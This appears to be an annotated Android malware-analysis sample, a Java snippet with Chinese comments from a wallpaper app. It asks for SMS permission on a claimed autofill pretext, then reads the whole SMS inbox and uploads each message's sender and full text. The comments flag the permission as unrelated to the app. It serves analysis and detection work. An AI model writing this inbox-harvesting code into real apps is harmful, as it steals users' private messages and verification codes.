// 样本上下文: 壁纸 App, targetSdk 34。引导页写"开启短信
// 权限自动填验证码"。manifest 申请 READ_SMS + RECEIVE_SMS。
public class SmsSync {
    void collect() {
        Cursor c = resolver.query(Uri.parse("content://sms/inbox"),
                null, null, null, null);            // 全收件箱, 无发件人过滤
        while (c.moveToNext()) {
            upload(c.getString(c.getColumnIndex("address")),
                   c.getString(c.getColumnIndex("body")));  // 正文整条上传
        }
    }
}
// 无手动输入兜底的登录它也没有, 这权限和壁纸功能无关。
